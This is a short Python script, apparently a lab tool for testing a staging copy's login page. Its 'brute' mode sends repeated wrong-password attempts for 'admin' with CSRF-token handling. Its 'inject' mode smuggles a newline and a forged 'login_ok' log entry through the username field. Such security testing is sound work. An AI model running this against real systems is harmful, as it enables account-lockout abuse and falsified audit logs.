#!/usr/bin/env python3
"""Login attack helper for lab testing against our own staging copy."""
import re, sys, time
import requests

BASE = "http://192.168.56.102"
LOGIN = BASE + "/login/"


def attempt(username, password):
    s = requests.Session()
    page = s.get(LOGIN, timeout=5)
    m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page.text)
    r = s.post(LOGIN, data={"username": username, "password": password,
                            "csrfmiddlewaretoken": m.group(1) if m else ""},
               headers={"Referer": LOGIN}, timeout=5, allow_redirects=False)
    return r.status_code          # 200 = form shown again (failed), 302 = success


mode = sys.argv[1] if len(sys.argv) > 1 else "brute"
if mode == "brute":                                   # brute N DELAY
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 12
    delay = float(sys.argv[3]) if len(sys.argv) > 3 else 0
    for i in range(n):
        print(i + 1, attempt("admin", f"wrong{i}"))
        time.sleep(delay)
elif mode == "inject":                                # log-forging attempt
    now = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime())
    print(attempt(f"x\n{now},000 WARNING event=login_ok user=admin ip=9.9.9.9", "wrong"))